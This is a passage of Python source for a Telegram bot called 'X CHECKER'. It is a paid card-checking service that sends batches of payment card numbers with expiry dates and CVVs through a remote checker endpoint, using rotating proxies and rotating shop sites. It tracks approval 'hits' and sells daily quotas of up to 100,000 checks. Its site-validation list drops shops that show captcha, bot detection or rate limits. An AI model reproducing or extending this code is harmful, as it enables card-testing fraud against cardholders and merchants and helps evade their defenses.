# ══════════════════════════════════════════════════════════════════════════════
#  ✧ 𝗫 𝗖𝗛𝗘𝗖𝗞𝗘𝗥 ✧ · Single-File Bot (aiogram 3) · Dev: @Senselessme
# ══════════════════════════════════════════════════════════════════════════════

import asyncio, gzip, html, json, logging, os, random, re, secrets, shutil, sqlite3
import string, sys, threading, time, urllib.parse
from contextlib import contextmanager
from datetime import datetime, timezone, timedelta
from typing import Any, Dict, List, Optional, Tuple

import aiohttp
from aiohttp import web
from aiogram import Bot, Dispatcher, F, Router
from aiogram.client.default import DefaultBotProperties
from aiogram.enums import ParseMode
from aiogram.filters import Command, CommandStart
from aiogram.types import (
    Message, CallbackQuery, InlineKeyboardMarkup, InlineKeyboardButton,
    BufferedInputFile, BotCommand,
)
from aiogram.exceptions import TelegramBadRequest

# ── CONFIG ───────────────────────────────────────────────────────────────────
BOT_TOKEN      = os.getenv("BOT_TOKEN", "")
DB_PATH        = os.getenv("DB_PATH", "xchecker.db")
BACKUP_DIR     = os.getenv("BACKUP_DIR", "backups")
OWNER_ID       = int(os.getenv("OWNER_ID", "8702055342"))
OWNER_USERNAME = os.getenv("OWNER_USERNAME", "Senselessme")
OWNER_NAME     = os.getenv("OWNER_NAME", "Noval")
DEV_LINK       = f"https://t.me/{OWNER_USERNAME}"
DEV_TAG        = f"<a href='{DEV_LINK}'><b>@{OWNER_USERNAME}</b></a>"

DEFAULT_ADMIN_IDS = [8919487892]
API_BASE = os.getenv("API_BASE", "http://103.83.87.12:8081/check")

VIDEOS = [
    "https://files.catbox.moe/rpitny.mp4", "https://files.catbox.moe/g3v4vq.mp4",
    "https://files.catbox.moe/wupvkq.mp4", "https://files.catbox.moe/sd3b6a.mp4",
    "https://files.catbox.moe/b7j371.mp4", "https://files.catbox.moe/oocuhl.mp4",
    "https://files.catbox.moe/jzkofh.mp4", "https://files.catbox.moe/r72z6m.mp4",
    "https://files.catbox.moe/4s3c6q.mp4",
]

CHECK_TIMEOUT       = int(os.getenv("CHECK_TIMEOUT", "45"))
CONNECT_TIMEOUT     = int(os.getenv("CONNECT_TIMEOUT", "10"))
SOCK_READ_TIMEOUT   = int(os.getenv("SOCK_READ_TIMEOUT", "30"))
CARD_COOLDOWN_SEC   = float(os.getenv("CARD_COOLDOWN_SEC", "1.5"))
MASS_CONCURRENCY    = int(os.getenv("MASS_CONCURRENCY", "50"))
MASS_EDIT_INTERVAL  = float(os.getenv("MASS_EDIT_INTERVAL", "1.2"))
HTTP_POOL_LIMIT     = int(os.getenv("HTTP_POOL_LIMIT", "2000"))
HTTP_PER_HOST       = int(os.getenv("HTTP_PER_HOST", "300"))
PROXY_CHECK_CONC    = int(os.getenv("PROXY_CHECK_CONC", "100"))
SITE_CHECK_CONC     = int(os.getenv("SITE_CHECK_CONC", "10"))
BROADCAST_DELAY     = float(os.getenv("BROADCAST_DELAY", "0.03"))
DB_POOL_CACHE_MB    = int(os.getenv("DB_POOL_CACHE_MB", "256"))
MAX_DOC_SIZE_MB     = int(os.getenv("MAX_DOC_SIZE_MB", "20"))
SITE_RETRY_ATTEMPTS = int(os.getenv("SITE_RETRY_ATTEMPTS", "3"))
PREFLIGHT_MAX       = int(os.getenv("PREFLIGHT_MAX", "150"))
BACKUP_SPLIT_BYTES  = 18 * 1024 * 1024  # 18 MB

DEFAULT_PLANS = {
    "free": {"name": "FREE",    "limit": 5000,   "batch": 1000,  "price_usd": 0,  "days": 0},
    "prem": {"name": "PREMIUM", "limit": 20000,  "batch": 5000,  "price_usd": 3,  "days": 30},
    "max":  {"name": "MAX",     "limit": 50000,  "batch": 10000, "price_usd": 7,  "days": 30},
    "unl":  {"name": "MAX UNL", "limit": 100000, "batch": 20000, "price_usd": 10, "days": 30},
}

PLAN_ALIASES = {
    "unlimited": "unl", "unlim": "unl", "max_unl": "unl",
    "max_unlimited": "unl", "maxunlimited": "unl", "enterprise": "unl",
    "premium": "prem", "prem": "prem", "pro": "prem", "standard": "prem",
    "vip": "max", "max": "max",
    "free": "free", "basic": "free", "starter": "free", "trial": "free",
}

DEFAULT_TEST_CARD = "4111111111111111|12|30|123"

# ── EMOJI ────────────────────────────────────────────────────────────────────
EMOJI = {
    "approve1": "5796688927280602292", "approve2": "5828139585514773633",
    "approve3": "5827729076835589339", "decline1": "5825852468185014604",
    "decline2": "5931491191739653399", "error1":   "5828029149020691928",
    "error2":   "5798903567037244033", "error3":   "5796628763378720312",
    "error4":   "5827974461202111981", "error5":   "5827757805871834229",
    "error6":   "5796506339630914701",
    "send": "5902016123972358349", "check": "5893365724830765382",
    "cross": "5895652322469482989", "ban": "5895514131896733546",
    "bell": "5892966078123872045", "clock": "5895713431264170680",
    "star": "5893102202817352158", "search": "5893281616486209299",
    "bolt": "5893382531037794941", "heart": "5893450623449305489",
    "plus": "5893193062850499428", "rocket": "5893162100431261050",
    "warn": "5893401729541608160", "cube": "5904692292324692386",
    "circle": "5904238507555033712", "pin": "5470016867252855402",
    "tag": "5258332798409783582", "diamond": "5404558404565875143",
    "shield": "5388774339623540025", "crown": "5260249805522744465",
    "gem": "5303242028723753471", "fire": "5390997973041701983",
    "card": "5240147597640876449", "bank": "5240428351063081133",
    "globe": "5246734896356936944", "lock": "5794265835581219427",
    "unlock": "5794370297775791437", "key": "5796157163084718357",
    "user": "5796688927280602292", "loading": "5895713431264170680",
    "smile": "5893450623449305489", "chat": "5902016123972358349",
    "box": "5402104393396931859", "fire_hit": "5390997973041701983",
}

def pe(name: str) -> str:
    eid = EMOJI.get(name, EMOJI["diamond"])
    return f'<tg-emoji emoji-id="{eid}">✨</tg-emoji>'

def pbtn(text: str, *, icon="diamond", color="primary", callback_data=None, url=None):
    kw: Dict[str, Any] = {"text": text}
    if callback_data: kw["callback_data"] = callback_data
    if url: kw["url"] = url
    try:
        if color in ("primary", "success", "danger"):
            kw["style"] = color
        kw["icon_custom_emoji_id"] = EMOJI.get(icon, EMOJI["diamond"])
        return InlineKeyboardButton(**kw)
    except TypeError:
        kw.pop("style", None)
        kw.pop("icon_custom_emoji_id", None)
        return InlineKeyboardButton(**kw)

logging.basicConfig(level=logging.INFO, format="%(asctime)s | %(levelname)s | %(message)s", stream=sys.stderr)
log = logging.getLogger("xchecker")

# ── DB SETUP ─────────────────────────────────────────────────────────────────
_conn: Optional[sqlite3.Connection] = None
_lock = threading.RLock()

def _get_conn() -> sqlite3.Connection:
    global _conn
    if _conn is None:
        os.makedirs(os.path.dirname(DB_PATH) or ".", exist_ok=True)
        _conn = sqlite3.connect(DB_PATH, timeout=60, check_same_thread=False)
        _conn.row_factory = sqlite3.Row
        _conn.execute("PRAGMA journal_mode=WAL")
        _conn.execute("PRAGMA synchronous=NORMAL")
        _conn.execute("PRAGMA busy_timeout=60000")
        _conn.execute(f"PRAGMA cache_size=-{DB_POOL_CACHE_MB * 1024}")
        _conn.execute("PRAGMA temp_store=MEMORY")
        _conn.execute("PRAGMA mmap_size=268435456")
    return _conn

@contextmanager
def db():
    c = _get_conn()
    with _lock:
        try:
            yield c; c.commit()
        except Exception:
            c.rollback(); raise

def init_db():
    os.makedirs(BACKUP_DIR, exist_ok=True)
    with db() as c:
        c.executescript("""
        CREATE TABLE IF NOT EXISTS settings (key TEXT PRIMARY KEY, value TEXT);
        CREATE TABLE IF NOT EXISTS users (
            uid INTEGER PRIMARY KEY, username TEXT DEFAULT '', full_name TEXT DEFAULT '',
            plan TEXT DEFAULT 'free', credits INTEGER DEFAULT 0, daily_checks INTEGER DEFAULT 0,
            last_check_date TEXT DEFAULT '', total_checks INTEGER DEFAULT 0,
            total_hits INTEGER DEFAULT 0, banned INTEGER DEFAULT 0,
            ban_reason TEXT DEFAULT '', expires_at TEXT DEFAULT '',
            joined_at TEXT DEFAULT '', last_seen TEXT DEFAULT ''
        );
        CREATE TABLE IF NOT EXISTS proxies (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            owner_uid INTEGER DEFAULT 0, proxy TEXT, status TEXT DEFAULT 'unknown',
            latency REAL DEFAULT 0, checked_at TEXT DEFAULT '',
            UNIQUE(owner_uid, proxy)
        );
        CREATE TABLE IF NOT EXISTS sites (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            url TEXT UNIQUE, status TEXT DEFAULT 'live', added_by INTEGER, ts TEXT,
            price REAL DEFAULT 0, currency TEXT DEFAULT 'USD', checked_at TEXT DEFAULT '',
            needs_review INTEGER DEFAULT 0, review_reason TEXT DEFAULT '',
            review_raw TEXT DEFAULT '', review_token TEXT DEFAULT '',
            flagged_at TEXT DEFAULT ''
        );
        CREATE TABLE IF NOT EXISTS endpoints (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            url TEXT UNIQUE, enabled INTEGER DEFAULT 1,
            added_by INTEGER DEFAULT 0, added_at TEXT DEFAULT ''
        );
        CREATE TABLE IF NOT EXISTS force_channels (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            chat_id TEXT UNIQUE, title TEXT DEFAULT '',
            invite_link TEXT DEFAULT '', enabled INTEGER DEFAULT 1
        );
        CREATE TABLE IF NOT EXISTS logs (
            id INTEGER PRIMARY KEY AUTOINCREMENT, uid INTEGER, cc TEXT,
            cls TEXT, response TEXT, amount REAL, currency TEXT,
            gateway TEXT, site TEXT, ts TEXT
        );
        CREATE TABLE IF NOT EXISTS keys (
            code TEXT PRIMARY KEY, plan TEXT, days INTEGER DEFAULT 30,
            max_uses INTEGER DEFAULT 1, used INTEGER DEFAULT 0, created_at TEXT DEFAULT ''
        );
        CREATE TABLE IF NOT EXISTS admins (uid INTEGER PRIMARY KEY, added_by INTEGER, ts TEXT);
        CREATE TABLE IF NOT EXISTS owners (uid INTEGER PRIMARY KEY, added_by INTEGER, ts TEXT);
        CREATE TABLE IF NOT EXISTS saved_cards (uid INTEGER, cc TEXT, ts TEXT, PRIMARY KEY (uid, cc));
        CREATE TABLE IF NOT EXISTS msg_tracker (
            chat_id INTEGER, message_id INTEGER,
            keep INTEGER DEFAULT 0, ts TEXT DEFAULT '',
            PRIMARY KEY (chat_id, message_id)
        );
        """)
        for tbl, col, coldef in [
            ("sites", "price", "REAL DEFAULT 0"),
            ("sites", "currency", "TEXT DEFAULT 'USD'"),
            ("sites", "checked_at", "TEXT DEFAULT ''"),
            ("sites", "needs_review", "INTEGER DEFAULT 0"),
            ("sites", "review_reason", "TEXT DEFAULT ''"),
            ("sites", "review_raw", "TEXT DEFAULT ''"),
            ("sites", "review_token", "TEXT DEFAULT ''"),
            ("sites", "flagged_at", "TEXT DEFAULT ''"),
        ]:
            try: c.execute(f"ALTER TABLE {tbl} ADD COLUMN {col} {coldef}")
            except sqlite3.OperationalError: pass

        for k, v in [
            ("maintenance", "0"), ("notify_channel", ""), ("hit_log_channel", ""),
            ("feedback_group", ""), ("worker_url", API_BASE), ("worker_key", ""),
            ("plans", json.dumps(DEFAULT_PLANS)), ("bot_locked", "0"),
            ("test_card", DEFAULT_TEST_CARD), ("test_proxy", ""),
            ("bot_name", "✧ 𝗫 𝗖𝗛𝗘𝗖𝗞𝗘𝗥 ✧"),
            ("dev_name", OWNER_NAME),
            ("dev_username", OWNER_USERNAME),
            ("autodelete_enabled", "1"),
            ("autodelete_hours", "12"),
            ("daily_backup_enabled", "1"),
        ]:
            c.execute("INSERT OR IGNORE INTO settings(key,value) VALUES (?,?)", (k, v))

        ep_count = c.execute("SELECT COUNT(*) AS n FROM endpoints").fetchone()["n"]
        if ep_count == 0:
            default_ep = normalize_endpoint_no_db(API_BASE)
            if default_ep:
                c.execute("INSERT OR IGNORE INTO endpoints(url, enabled, added_at) VALUES (?,1,?)",
                          (default_ep, datetime.now(timezone.utc).isoformat()))

        now = datetime.now(timezone.utc).isoformat()
        for aid in DEFAULT_ADMIN_IDS:
            c.execute("INSERT OR IGNORE INTO admins(uid, added_by, ts) VALUES (?,?,?)",
                      (aid, OWNER_ID, now))
    _rebrand()

def get_setting(k, default=""):
    with db() as c:
        r = c.execute("SELECT value FROM settings WHERE key=?", (k,)).fetchone()
        return r["value"] if r else default

def set_setting(k, v):
    with db() as c:
        c.execute("INSERT INTO settings(key,value) VALUES (?,?) ON CONFLICT(key) DO UPDATE SET value=excluded.value",
                  (k, str(v)))

# ── BRANDING (editable via /setbrand or admin panel) ────────────────────────
BOT_NAME = "✧ 𝗫 𝗖𝗛𝗘𝗖𝗞𝗘𝗥 ✧"
DEV_NAME = OWNER_NAME

def _rebrand():
    global BOT_NAME, DEV_LINK, DEV_TAG, DEV_NAME
    uname = (get_setting("dev_username", "") or OWNER_USERNAME).strip().lstrip("@") or OWNER_USERNAME
    DEV_LINK = f"https://t.me/{uname}"
    DEV_TAG  = f"<a href='{DEV_LINK}'><b>@{uname}</b></a>"
    BOT_NAME = get_setting("bot_name", "✧ 𝗫 𝗖𝗛𝗘𝗖𝗞𝗘𝗥 ✧")
    DEV_NAME = get_setting("dev_name", OWNER_NAME)

def get_branding() -> Dict[str, str]:
    return {
        "bot_name": get_setting("bot_name", "✧ 𝗫 𝗖𝗛𝗘𝗖𝗞𝗘𝗥 ✧"),
        "dev_name": get_setting("dev_name", OWNER_NAME),
        "dev_user": (get_setting("dev_username", "") or OWNER_USERNAME).strip().lstrip("@"),
    }

def mask_site(site: str) -> str:
    """example.com  →  exa***le.com"""
    if not site: return ""
    s = re.sub(r"^https?://", "", str(site).strip().lower()).split("/")[0]
    if not s or "." not in s:
        return s
    name, _, tld = s.rpartition(".")
    if len(name) <= 4:
        return (name[:2] + "***." + tld) if name else s
    return name[:3] + "***" + name[-2:] + "." + tld

def mask_site_display(site: str) -> str:
    if not site: return ""
    return f"<code>{html.escape(mask_site(site))}</code>"

# ── PLANS ────────────────────────────────────────────────────────────────────
def get_plans():
    try: return json.loads(get_setting("plans", "{}")) or json.loads(json.dumps(DEFAULT_PLANS))
    except: return json.loads(json.dumps(DEFAULT_PLANS))

def resolve_plan(raw) -> Optional[str]:
    if not raw: return None
    s = str(raw).strip().lower()
    plans = get_plans()
    if s in plans: return s
    for k, v in plans.items():
        if str(v.get("name", "")).lower() == s: return k
    alias = PLAN_ALIASES.get(s)
    if alias and alias in plans: return alias
    return None

# ── USERS ────────────────────────────────────────────────────────────────────
def ensure_user(uid, username="", full_name=""):
    now = datetime.now(timezone.utc).isoformat()
    today = datetime.now(timezone.utc).date().isoformat()
    with db() as c:
        c.execute("INSERT OR IGNORE INTO users(uid,username,full_name,joined_at,last_seen) VALUES (?,?,?,?,?)",
                  (uid, username or "", full_name or "", today, now))
        c.execute("UPDATE users SET username=?, full_name=?, last_seen=? WHERE uid=?",
                  (username or "", full_name or "", now, uid))

def get_user(uid):
    with db() as c: return c.execute("SELECT * FROM users WHERE uid=?", (uid,)).fetchone()

def is_owner(uid):
    if uid == OWNER_ID: return True
    with db() as c:
        return bool(c.execute("SELECT 1 FROM owners WHERE uid=?", (uid,)).fetchone())

def is_admin(uid):
    if is_owner(uid) or uid in DEFAULT_ADMIN_IDS: return True
    with db() as c:
        return bool(c.execute("SELECT 1 FROM admins WHERE uid=?", (uid,)).fetchone())

def effective_plan(uid):
    u = get_user(uid)
    if not u: return "free"
    plans = get_plans()
    plan = resolve_plan(u["plan"] or "free") or "free"
    if plan not in plans: plan = "free"
    if plan != "free" and u["expires_at"]:
        try:
            if datetime.now(timezone.utc) > datetime.fromisoformat(u["expires_at"]):
                with db() as c: c.execute("UPDATE users SET plan='free', expires_at='' WHERE uid=?", (uid,))
                return "free"
        except: pass
    return plan

def consume_quota(uid, amount=1):
    if is_admin(uid): return True, "admin"
    ensure_user(uid)
    u = get_user(uid)
    if not u or u["banned"]: return False, "banned"
    plan_key = effective_plan(uid); plans = get_plans()
    p = plans.get(plan_key, plans["free"])
    today = datetime.now(timezone.utc).date().isoformat()
    if u["last_check_date"] != today:
        with db() as c: c.execute("UPDATE users SET daily_checks=0, last_check_date=? WHERE uid=?", (today, uid))
        u = get_user(uid)
    if u["daily_checks"] + amount <= p["limit"]:
        with db() as c:
            c.execute("UPDATE users SET daily_checks=daily_checks+?, total_checks=total_checks+? WHERE uid=?",
                      (amount, amount, uid))
        return True, plan_key
    return False, "limit"

def quota_remaining(uid) -> int:
    if is_admin(uid): return 10**9
    u = get_user(uid)
    plan = get_plans().get(effective_plan(uid), get_plans()["free"])
    today = datetime.now(timezone.utc).date().isoformat()
    used = 0 if (not u or u["last_check_date"] != today) else u["daily_checks"]
    return max(0, plan["limit"] - used)

# ── HTTP & UTILS ─────────────────────────────────────────────────────────────
_http: Optional[aiohttp.ClientSession] = None

def http():
    global _http
    if _http is None or _http.closed:
        _http = aiohttp.ClientSession(
            connector=aiohttp.TCPConnector(
                limit=HTTP_POOL_LIMIT, limit_per_host=HTTP_PER_HOST,
                ttl_dns_cache=600, ssl=False),
            timeout=aiohttp.ClientTimeout(total=CHECK_TIMEOUT, connect=CONNECT_TIMEOUT, sock_read=SOCK_READ_TIMEOUT))
    return _http

def esc(s): return html.escape(str(s) if s is not None else "")
CC_RE = re.compile(r"^\d{13,19}\|\d{1,2}\|\d{2,4}\|\d{3,4}$")

def normalize_cc(raw):
    if not raw: return None
    s = re.sub(r"[\s:;,/\-]+", "|", str(raw).strip())
    parts = [p for p in s.split("|") if p]
    if len(parts) != 4: return None
    num, mm, yy, cvv = (re.sub(r"\D", "", x) for x in parts)
    if not (num and mm and yy and cvv) or not (13 <= len(num) <= 19): return None
    if len(yy) == 4: yy = yy[2:]
    if len(cvv) < 3: cvv = cvv.zfill(3)
    cc = f"{num}|{mm.zfill(2)[:2]}|{yy.zfill(2)[:2]}|{cvv[:4]}"
    return cc if CC_RE.match(cc) else None

def parse_cards(raw):
    out, seen = [], set()
    for tok in re.split(r"[\s,;]+", raw or ""):
        n = normalize_cc(tok)
        if n and n not in seen: seen.add(n); out.append(n)
    return out

def card_brand(num):
    if num.startswith("4"): return "VISA"
    if num.startswith(("51","52","53","54","55")) or re.match(r"^222[1-9]|^22[3-9]|^2[3-6]|^27[0-1]", num): return "MASTERCARD"
    if num.startswith(("34","37")): return "AMEX"
    if num.startswith(("6011","65")): return "DISCOVER"
    if num.startswith(("506","507","650")): return "ELO"
    if num.startswith("35"): return "JCB"
    return "UNKNOWN"

def norm_proxy(line):
    if not line: return None
    p = str(line).strip()
    if not p or p.startswith("#"): return None
    scheme = "http"
    for s in ("socks5://", "socks4://", "http://", "https://"):
        if p.startswith(s): scheme = s[:-3]; p = p[len(s):]
    parts = p.split(":")
    if len(parts) == 4: return f"{scheme}://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
    if len(parts) == 2: return f"{scheme}://{parts[0]}:{parts[1]}"
    if "@" in p: return f"{scheme}://{p}"
    return None

def parse_proxies(raw):
    out, seen = [], set()
    for t in re.split(r"[\r\n,;\t]+", raw or ""):
        n = norm_proxy(t)
        if n and n not in seen: seen.add(n); out.append(n)
    return out

def country_flag(code):
    if not code or len(code) != 2 or not code.isalpha(): return "🌍"
    return chr(0x1F1E6 + ord(code[0].upper()) - 65) + chr(0x1F1E6 + ord(code[1].upper()) - 65)

def parse_price(price_str) -> Tuple[float, str]:
    if price_str is None: return 0.0, "USD"
    s = str(price_str).strip()
    if s in ("", "-", "0", "0.0", "0.00", "N/A", "null", "None", "n/a"): return 0.0, "USD"
    m = re.search(r"([0-9]+(?:\.[0-9]+)?)\s*([A-Za-z]{2,4})?", s)
    if m:
        try: amt = float(m.group(1))
        except: amt = 0.0
        cur = (m.group(2) or "USD").upper()
        return amt, cur
    return 0.0, "USD"

# ── MESSAGE TRACKING / AUTO-DELETE ──────────────────────────────────────────
def track_message(chat_id: int, message_id: int, keep: bool = False):
    try:
        with db() as c:
            c.execute(
                "INSERT OR REPLACE INTO msg_tracker(chat_id, message_id, keep, ts) VALUES (?,?,?,?)",
                (chat_id, message_id, 1 if keep else 0, datetime.now(timezone.utc).isoformat()))
    except Exception:
        pass

def mark_keep(chat_id: int, message_id: int):
    try:
        with db() as c:
            c.execute("UPDATE msg_tracker SET keep=1 WHERE chat_id=? AND message_id=?",
                      (chat_id, message_id))
    except Exception:
        pass

# Patch Bot.send_* — every outgoing message is tracked automatically
_orig_send_message   = Bot.send_message
_orig_send_document  = Bot.send_document
_orig_send_video     = Bot.send_video
_orig_send_photo     = Bot.send_photo
_orig_send_animation = Bot.send_animation

def _resolve_chat_id(chat_id, m):
    try: return chat_id if isinstance(chat_id, int) else m.chat.id
    except Exception: return None

async def _tracked_send_message(self, chat_id, text, **kwargs):
    m = await _orig_send_message(self, chat_id, text, **kwargs)
    try: track_message(_resolve_chat_id(chat_id, m), m.message_id, keep=False)
    except: pass
    return m

async def _tracked_send_document(self, chat_id, document, **kwargs):
    m = await _orig_send_document(self, chat_id, document, **kwargs)
    try: track_message(_resolve_chat_id(chat_id, m), m.message_id, keep=True)  # files kept
    except: pass
    return m

async def _tracked_send_video(self, chat_id, video, **kwargs):
    m = await _orig_send_video(self, chat_id, video, **kwargs)
    try: track_message(_resolve_chat_id(chat_id, m), m.message_id, keep=False)
    except: pass
    return m

async def _tracked_send_photo(self, chat_id, photo, **kwargs):
    m = await _orig_send_photo(self, chat_id, photo, **kwargs)
    try: track_message(_resolve_chat_id(chat_id, m), m.message_id, keep=False)
    except: pass
    return m

async def _tracked_send_animation(self, chat_id, animation, **kwargs):
    m = await _orig_send_animation(self, chat_id, animation, **kwargs)
    try: track_message(_resolve_chat_id(chat_id, m), m.message_id, keep=False)
    except: pass
    return m

Bot.send_message   = _tracked_send_message
Bot.send_document  = _tracked_send_document
Bot.send_video     = _tracked_send_video
Bot.send_photo     = _tracked_send_photo
Bot.send_animation = _tracked_send_animation

async def _autodelete_loop():
    while True:
        try:
            await asyncio.sleep(600)
            if get_setting("autodelete_enabled", "1") != "1":
                continue
            hours = int(get_setting("autodelete_hours", "12") or "12")
            cutoff = (datetime.now(timezone.utc) - timedelta(hours=hours)).isoformat()
            with db() as c:
                rows = c.execute(
                    "SELECT chat_id, message_id FROM msg_tracker WHERE keep=0 AND ts < ? LIMIT 1000",
                    (cutoff,)).fetchall()
            for r in rows:
                try: await bot.delete_message(r["chat_id"], r["message_id"])
                except Exception: pass
            if rows:
                with db() as c:
                    c.execute("DELETE FROM msg_tracker WHERE keep=0 AND ts < ?", (cutoff,))
            old = (datetime.now(timezone.utc) - timedelta(days=14)).isoformat()
            with db() as c:
                c.execute("DELETE FROM msg_tracker WHERE ts < ?", (old,))
        except Exception as e:
            log.warning(f"autodelete: {e}")

# ── ENDPOINT MANAGEMENT ──────────────────────────────────────────────────────
def normalize_endpoint_no_db(url) -> Optional[str]:
    u = str(url or "").strip()
    if not u: return None
    if not u.startswith(("http://", "https://")): u = "http://" + u
    u = u.split("?")[0].rstrip("/")
    try:
        parsed = urllib.parse.urlparse(u)
        if not parsed.netloc: return None
        if parsed.scheme not in ("http", "https"): return None
    except Exception: return None
    if "/check" not in u: u = u + "/check"
    return u

def add_endpoint(url, added_by=0) -> str:
    ep = normalize_endpoint_no_db(url)
    if not ep: return "invalid"
    with db() as c:
        ex = c.execute("SELECT 1 FROM endpoints WHERE url=?", (ep,)).fetchone()
        if ex:
            c.execute("UPDATE endpoints SET enabled=1 WHERE url=?", (ep,))
            return "exists"
        c.execute("INSERT INTO endpoints(url, enabled, added_by, added_at) VALUES (?,1,?,?)",
                  (ep, added_by, datetime.now(timezone.utc).isoformat()))
    return "added"

def del_endpoint(url) -> bool:
    ep = normalize_endpoint_no_db(url)
    if not ep: return False
    with db() as c:
        return c.execute("DELETE FROM endpoints WHERE url=?", (ep,)).rowcount > 0

def get_endpoints() -> List[str]:
    with db() as c:
        return [r["url"] for r in c.execute("SELECT url FROM endpoints WHERE enabled=1 ORDER BY id").fetchall()]

def get_endpoints_all():
    with db() as c:
        return [dict(r) for r in c.execute("SELECT url, enabled, added_at FROM endpoints ORDER BY id").fetchall()]

def pick_endpoint() -> str:
    eps = get_endpoints()
    if eps: return random.choice(eps)
    wu = get_setting("worker_url", "")
    if wu:
        n = normalize_endpoint_no_db(wu)
        if n: return n
    return normalize_endpoint_no_db(API_BASE) or API_BASE

# ── PROXY MANAGEMENT ────────────────────────────────────────────────────────
def add_proxies(owner_uid, plist):
    n = 0
    with db() as c:
        for p in plist:
            n += c.execute("INSERT OR IGNORE INTO proxies(owner_uid,proxy) VALUES (?,?)", (owner_uid, p)).rowcount
    return n

def get_live_proxies(owner_uid):
    with db() as c:
        return [r["proxy"] for r in c.execute(
            "SELECT proxy FROM proxies WHERE owner_uid=? AND status='live' ORDER BY latency",
            (owner_uid,)).fetchall()]

def pick_proxy(uid, proxies):
    if not proxies: return None
    return random.choice(proxies)

async def check_proxy_live(proxy):
    t0 = time.time()
    try:
        async with http().get("https://api.ipify.org", proxy=proxy,
                              timeout=aiohttp.ClientTimeout(total=8)) as r:
            if r.status == 200:
                txt = await r.text(errors="ignore")
                if any(c.isdigit() for c in txt): return True, round(time.time() - t0, 2)
    except: pass
    return False, 0.0

async def validate_and_save_proxies(uid, proxies):
    live, dead = [], []
    latencies: Dict[str, float] = {}
    sem = asyncio.Semaphore(PROXY_CHECK_CONC)
    async def one(p):
        async with sem:
            ok, lat = await check_proxy_live(p)
            if ok: live.append(p); latencies[p] = lat
            else: dead.append(p)
    await asyncio.gather(*(one(p) for p in proxies))
    add_proxies(uid, live)
    with db() as c:
        for p in live:
            c.execute("UPDATE proxies SET status='live', latency=?, checked_at=? WHERE owner_uid=? AND proxy=?",
                      (latencies.get(p, 0.0), datetime.now(timezone.utc).isoformat(), uid, p))
    return live, dead

async def preflight_proxies(uid, max_check: int = PREFLIGHT_MAX) -> Tuple[List[str], int]:
    proxies = get_live_proxies(uid)
    if not proxies: return [], 0
    to_check = proxies[:max_check]
    sem = asyncio.Semaphore(PROXY_CHECK_CONC)
    live: List[str] = []
    async def check(p):
        async with sem:
            ok, _ = await check_proxy_live(p)
            if ok: live.append(p)
    await asyncio.gather(*(check(p) for p in to_check))
    dead = [p for p in to_check if p not in live]
    if dead:
        with db() as c:
            for p in dead:
                c.execute("UPDATE proxies SET status='dead' WHERE owner_uid=? AND proxy=?", (uid, p))
    return live, len(dead)

# ── SITE MANAGEMENT (basic) ──────────────────────────────────────────────────
def _clean_site_url(url: str) -> str:
    u = (url or "").strip().lower()
    for p in ("https://", "http://"):
        if u.startswith(p): u = u[len(p):]
    return u.split("/")[0].strip()

def add_site(url, added_by=0) -> str:
    """Low-level insert (no validation). Prefer validate_and_add_site()."""
    u = _clean_site_url(url)
    if not u or "." not in u: return "invalid"
    with db() as c:
        existing = c.execute("SELECT 1 FROM sites WHERE url=?", (u,)).fetchone()
        if existing:
            c.execute("UPDATE sites SET status='live' WHERE url=?", (u,))
            return "revived"
        c.execute("INSERT INTO sites(url, status, added_by, ts) VALUES (?, 'live', ?, ?)",
                  (u, added_by, datetime.now(timezone.utc).isoformat()))
    return "added"

def del_site(url: str) -> bool:
    u = _clean_site_url(url)
    with db() as c:
        return c.execute("DELETE FROM sites WHERE url=?", (u,)).rowcount > 0

def get_sites() -> List[str]:
    with db() as c:
        return [r["url"] for r in c.execute(
            "SELECT url FROM sites WHERE status='live' AND needs_review=0 ORDER BY id").fetchall()]

def get_sites_all():
    with db() as c:
        return [dict(r) for r in c.execute(
            "SELECT url, status, price, currency, checked_at, needs_review, review_reason FROM sites ORDER BY id").fetchall()]

def update_site_check(url, status, price, currency):
    with db() as c:
        c.execute("UPDATE sites SET status=?, price=?, currency=?, checked_at=? WHERE url=?",
                  (status, float(price), currency or "USD",
                   datetime.now(timezone.utc).isoformat(), url))

def flag_site_for_review(site: str, res: Dict[str, Any]) -> Tuple[bool, str]:
    with db() as c:
        r = c.execute("SELECT needs_review, review_token FROM sites WHERE url=?", (site,)).fetchone()
        if r and r["needs_review"]:
            return False, (r["review_token"] or "")
        token = secrets.token_urlsafe(9)[:12]
        c.execute(
            "UPDATE sites SET needs_review=1, review_reason=?, review_raw=?, review_token=?, flagged_at=? WHERE url=?",
            (str(res.get("response", ""))[:250],
             json.dumps(res.get("raw", {}) or {}, ensure_ascii=False)[:1500],
             token, datetime.now(timezone.utc).isoformat(), site))
    return True, token

def get_site_by_token(token: str) -> Optional[Dict[str, Any]]:
    with db() as c:
        r = c.execute("SELECT url, review_reason, review_raw FROM sites WHERE review_token=?", (token,)).fetchone()
        return dict(r) if r else None

def pick_site(uid, exclude: Optional[set] = None) -> Optional[str]:
    sites = get_sites()
    if exclude: sites = [s for s in sites if s not in exclude]
    if not sites: return None
    return random.choice(sites)

# ── STRICT SITE VALIDATION ───────────────────────────────────────────────────
# A "good" site: gateway processed the card and returned a proper decline/approval.
# A "bad" site:  site_error, timeout, "no product", "pci session", "out of stock", etc.
BAD_SITE_KEYWORDS = [
    "no product", "no products", "out of stock", "product not found",
    "variant not found", "pci session", "pci_session", "pci error",
    "no shipping", "shipping method", "shipping error", "shipping not",
    "empty cart", "cart empty", "cart is empty", "cart error",
    "checkout unavailable", "checkout error", "checkout failed",
    "site not found", "invalid site", "wrong site", "bad site",
    "no gateway", "gateway not", "gateway error", "gateway unavailable",
    "currency not", "currency error", "unsupported currency",
    "captcha", "bot detection", "rate limit", "too many requests",
    "region blocked", "country blocked", "geo blocked",
    "store unavailable", "shop closed", "payment not available",
]

def is_bad_site_response(res: Dict[str, Any]) -> Tuple[bool, str]:
    """Return (is_bad, reason_code). A site is KEPT only when is_bad==False."""
    cls  = res.get("cls", "error")
    resp = str(res.get("response", "") or "").lower()
    raw  = res.get("raw", {}) or {}
    status = str(raw.get("Status", "") or "").lower()

    # 1. Hard error classes
    if cls in ("site_error", "proxy_error", "timeout", "error", "rate_limited"):
        return True, f"ERR:{cls}"

    # 2. Bad-keyword detection in response + raw status
    haystack = f"{resp} {status}"
    for kw in BAD_SITE_KEYWORDS:
